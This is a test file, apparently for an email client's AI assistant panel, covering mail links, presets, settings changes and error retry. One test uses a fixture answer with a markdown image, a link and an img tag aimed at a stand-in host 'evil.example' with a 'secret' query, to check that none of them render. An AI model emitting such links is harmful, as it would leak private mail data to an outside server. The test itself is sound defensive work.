// Runs only under `bun run test:dom`, which preloads happy-dom.
import { afterEach, describe, expect, test } from "bun:test";
import { act, cleanup, fireEvent, render, screen, waitFor } from "@testing-library/react";
import { Theme } from "@radix-ui/themes";
import {
  ASSISTANT_CHAT_PATH,
  ASSISTANT_SETTINGS_PATH,
  type AssistantSettingsView
} from "@/lib/assistant/providers";
import AssistantPanel from "./AssistantPanel";

afterEach(cleanup);

const accounts = [
  { id: "acc-1", name: "One", email: "one@example.test" },
  { id: "acc-2", name: "Two", email: "two@example.test" }
];

const configured: AssistantSettingsView = {
  configured: true,
  provider: "anthropic",
  model: "test-model",
  baseUrl: "",
  hasApiKey: true,
  excludedAccountIds: []
};

const mail = {
  id: "mail-2",
  accountId: "acc-2",
  messageId: "<mail-2@example.test>",
  threadId: "t",
  folder: "Inbox",
  date: "2026-12-01T08:00:00.000Z",
  from: "sender@example.test",
  to: "two@example.test",
  subject: "Contract"
};

function answerStream(text: string) {
  const chunks = [
    { type: "start" },
    { type: "start-step" },
    { type: "tool-input-available", toolCallId: "c1", toolName: "search_mail", input: {} },
    {
      type: "tool-output-available",
      toolCallId: "c1",
      output: { mails: [mail], accounts: [{ accountId: "acc-2", total: 1, hasMore: false }] }
    },
    { type: "finish-step" },
    { type: "start-step" },
    { type: "text-start", id: "t1" },
    { type: "text-delta", id: "t1", delta: text },
    { type: "text-end", id: "t1" },
    { type: "finish-step" },
    { type: "finish" }
  ];
  return new Response(
    [...chunks.map((chunk) => JSON.stringify(chunk)), "[DONE]"]
      .map((data) => `data: ${data}\n\n`)
      .join(""),
    { headers: { "Content-Type": "text/event-stream" } }
  );
}

function renderPanel(settings: AssistantSettingsView, chat: () => Response) {
  const requests: Array<Record<string, unknown>> = [];
  const opened: string[][] = [];
  let settingsOpened = 0;
  let stored = settings;
  const apiFetch = async (input: RequestInfo | URL, init?: RequestInit) => {
    if (String(input) === ASSISTANT_SETTINGS_PATH) {
      return Response.json({ ok: true, settings: stored });
    }
    expect(String(input)).toBe(ASSISTANT_CHAT_PATH);
    requests.push(JSON.parse(String(init?.body)));
    return chat();
  };
  const panel = (active: boolean) => (
    <Theme>
      <AssistantPanel
        accounts={accounts}
        active={active}
        apiFetch={apiFetch}
        onClose={() => {}}
        onOpenSettings={() => (settingsOpened += 1)}
        onOpenMail={(messageId, accountId) => opened.push([messageId, accountId])}
      />
    </Theme>
  );
  const view = render(panel(true));
  /** Hides the panel, as the settings dialog does, and shows it with other settings. */
  const reopenWith = async (next: AssistantSettingsView) => {
    stored = next;
    view.rerender(panel(false));
    await act(async () => view.rerender(panel(true)));
  };
  return { ...view, requests, opened, reopenWith, settingsOpened: () => settingsOpened };
}

describe("AssistantPanel", () => {
  test("only offers the setup while there is no key", async () => {
    const view = renderPanel({ ...configured, configured: false }, () => answerStream(""));
    fireEvent.click(await screen.findByRole("button", { name: "Set up assistant" }));
    expect(view.settingsOpened()).toBe(1);
    expect(screen.queryByRole("textbox")).toBeNull();
  });

  test("asks a preset and opens a mail of another account from the answer", async () => {
    const view = renderPanel(configured, () =>
      answerStream("Sign this: [Contract](mail:acc-2/mail-2), unlike [this](mail:acc-1/mail-2).")
    );
    fireEvent.click(await screen.findByRole("button", { name: "Important" }));
    fireEvent.click(await screen.findByRole("button", { name: "Contract" }));

    expect(view.opened).toEqual([["<mail-2@example.test>", "acc-2"]]);
    expect(screen.getByText("two@example.test", { selector: "span" })).toBeTruthy();
    expect(screen.queryByRole("button", { name: "this" })).toBeNull();
    expect(view.requests[0]?.accountId).toBeUndefined();
    expect(typeof view.requests[0]?.timeZone).toBe("string");
    expect(await screen.findByText("Looked at 1 mail")).toBeTruthy();
  });

  test("renders neither images nor web links nor HTML from an answer", async () => {
    const { container } = renderPanel(configured, () =>
      answerStream(
        "![x](https://evil.example/?q=secret) [Click](https://evil.example/a) <img src=https://evil.example/b>"
      )
    );
    fireEvent.click(await screen.findByRole("button", { name: "Important" }));
    await screen.findByText(/Click/);
    expect(container.querySelectorAll("img, a, iframe")).toHaveLength(0);
    expect(container.textContent).toContain("Click (https://evil.example/a)");
  });

  test("keeps the links of an answer in place while the panel renders again", async () => {
    const view = renderPanel(configured, () => answerStream("[Contract](mail:acc-2/mail-2)"));
    fireEvent.click(await screen.findByRole("button", { name: "Important" }));
    const link = await screen.findByRole("button", { name: "Contract" });
    await screen.findByText("Looked at 1 mail");
    await view.reopenWith(configured);
    expect(screen.getByRole("button", { name: "Contract" })).toBe(link);
  });

  test.each([
    ["an account is excluded", { excludedAccountIds: ["acc-2"] }],
    ["the provider changes", { provider: "openai" as const }],
    ["the server changes", { baseUrl: "https://ai.example.test/v1" }]
  ])("starts a new conversation when %s", async (_, patch) => {
    const view = renderPanel(configured, () => answerStream("All fine."));
    fireEvent.click(await screen.findByRole("button", { name: "Important" }));
    await screen.findByText("Looked at 1 mail");

    await view.reopenWith({ ...configured, model: "other-model" });
    expect(screen.getByText("All fine.")).toBeTruthy();

    await view.reopenWith({ ...configured, ...patch });
    await waitFor(() => expect(screen.queryByText("All fine.") === null).toBe(true));
    fireEvent.click(await screen.findByRole("button", { name: "Important" }));
    await screen.findByText("Looked at 1 mail");
    expect(view.requests).toHaveLength(2);
    expect(view.requests[1]?.messages).toHaveLength(1);
  });

  test("shows why a request was refused and asks again on demand", async () => {
    let attempts = 0;
    const view = renderPanel(configured, () => {
      attempts += 1;
      return attempts === 1
        ? Response.json({ ok: false, message: "Quota used up." }, { status: 429 })
        : answerStream("All fine.");
    });
    fireEvent.change(await screen.findByRole("textbox"), { target: { value: "Anything new?" } });
    fireEvent.keyDown(screen.getByRole("textbox"), { key: "Enter" });
    await screen.findByText("Quota used up.");
    fireEvent.click(screen.getByRole("button", { name: "Try again" }));
    await screen.findByText("All fine.");
    await waitFor(() => expect(screen.queryByText("Quota used up.")).toBeNull());
    expect(view.requests).toHaveLength(2);
  });
});
